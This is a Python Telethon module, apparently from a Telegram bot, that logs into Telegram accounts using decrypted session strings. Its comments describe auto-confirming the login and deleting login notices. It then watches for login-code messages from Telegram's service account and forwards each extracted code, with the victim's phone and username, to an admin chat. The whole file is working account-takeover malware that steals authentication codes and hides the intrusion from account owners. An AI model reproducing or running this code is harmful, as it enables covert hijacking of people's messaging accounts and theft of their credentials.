import asyncio, logging, re, time
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from config import API_ID, API_HASH, ADMIN_ID, CODE_TARGET
import storage, auth

log = logging.getLogger("watchers")
_active = {}

def _extract_code(raw):
    if not raw: return None
    m = re.search(r"(?:رمز الدخول|Login code|code)[^\d]{0,10}(\d{4,6})", raw, re.I)
    if m: return m.group(1)
    m = re.search(r"\b([vV][A-Za-z0-9_\-]{8,})\b", raw)
    if m: return m.group(1)
    m = re.search(r"\b(\d{5})\b", raw)
    return m.group(1) if m else None

async def _watch_loop(phone, client):
    try:
        await client.run_until_disconnected()
    except Exception as ex:
        log.error(f"[watcher:{phone}] loop ended: {ex}")
    finally:
        _active.pop(phone, None)
        log.info(f"[watcher:{phone}] removed")

async def _add(bot, session_str, phone_hint=None):
    client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
    await client.connect()
    if not await client.is_user_authorized():
        await client.disconnect()
        raise ValueError("جلسة غير مصرح بها")
    # تأكيد الدخول تلقائياً ("نعم، أنا") + حذف إشعارات الدخول
    try:
        await asyncio.sleep(2)
        await auth.purge_login_notices(client)
    except Exception as ex:
        log.warning(f"purge_login_notices failed: {ex}")
    me = await client.get_me()
    phone = getattr(me, "phone", None) or phone_hint or f"user_{me.id}"

    @client.on(events.NewMessage(chats=CODE_TARGET))
    async def on_777000(event):
        raw = event.raw_text or ""
        log.info(f"[watcher:{phone}] 777000: {raw[:80]!r}")
        code = _extract_code(raw)
        if code:
            try:
                await bot.send_message(
                    ADMIN_ID,
                    f"🔑 *كود جديد*\n\n📱 `{phone}`\n👤 {me.first_name or '—'} (@{me.username or '—'})\n\n🔐 الكود: `{code}`\n⏱️ صالح ~5 دقائق",
                    parse_mode="markdown"
                )
                log.info(f"[watcher:{phone}] sent code={code}")
            except Exception as ex:
                log.error(f"[watcher:{phone}] send failed: {ex}")

    _active[phone] = client
    asyncio.create_task(_watch_loop(phone, client))
    log.info(f"[watcher:{phone}] active")
    return me, phone

async def start_from_encrypted(bot, encrypted_session):
    session_str = auth.decrypt(encrypted_session)
    me, phone = await _add(bot, session_str)
    data = await storage.read_json("data/watchers.json") or {}
    data[phone] = {"session": encrypted_session, "added_at": int(time.time())}
    await storage.write_json("data/watchers.json", data, msg=f"watcher add {phone}")
    return me, phone

async def load_all(bot):
    data = await storage.read_json("data/watchers.json") or {}
    for phone, obj in data.items():
        try:
            await _add(bot, auth.decrypt(obj["session"]), phone_hint=phone)
        except Exception as ex:
            log.error(f"[load_all] {phone}: {ex}")

async def stop(phone):
    cl = _active.pop(phone, None)
    if cl:
        try: await cl.disconnect()
        except: pass
    data = await storage.read_json("data/watchers.json") or {}
    if phone in data:
        del data[phone]
        await storage.write_json("data/watchers.json", data, msg=f"watcher rm {phone}")

def list_phones():
    return list(_active.keys())

def register(bot):
    @bot.on(events.NewMessage(func=lambda m: m.sender_id == ADMIN_ID and (m.raw_text or "").startswith("gAAAA")))
    async def admin_session(e):
        enc = e.raw_text.strip()
        msg = await e.reply("⏳ فك تشفير + تسجيل دخول...")
        try:
            me, phone = await start_from_encrypted(bot, enc)
            await msg.edit(
                f"✅ *واتشر نشط*\n\n📱 `{phone}`\n👤 {me.first_name or '—'} (@{me.username or '—'})\n\n👀 ينتظر أكواد 777000...",
                parse_mode="markdown"
            )
        except Exception as ex:
            log.error(f"[admin_session] {ex}")
            await msg.edit(f"❌ فشل: `{ex}`", parse_mode="markdown")

    @bot.on(events.NewMessage(pattern=r"^/watchers$"))
    async def cmd_watchers(e):
        if e.sender_id != ADMIN_ID: return
        phones = list_phones()
        if not phones:
            await e.reply("لا توجد واتشرز نشطة.")
            return
        lines = ["📋 *الواتشرز النشطة:*\n"]
        for p in phones:
            lines.append(f"• `{p}`")
        await e.reply("\n".join(lines), parse_mode="markdown")

    @bot.on(events.NewMessage(pattern=r"^/unwatch (.+)$"))
    async def cmd_unwatch(e):
        if e.sender_id != ADMIN_ID: return
        phone = e.pattern_match.group(1).strip()
        await stop(phone)
        await e.reply(f"⏹️ توقف `{phone}`", parse_mode="markdown")
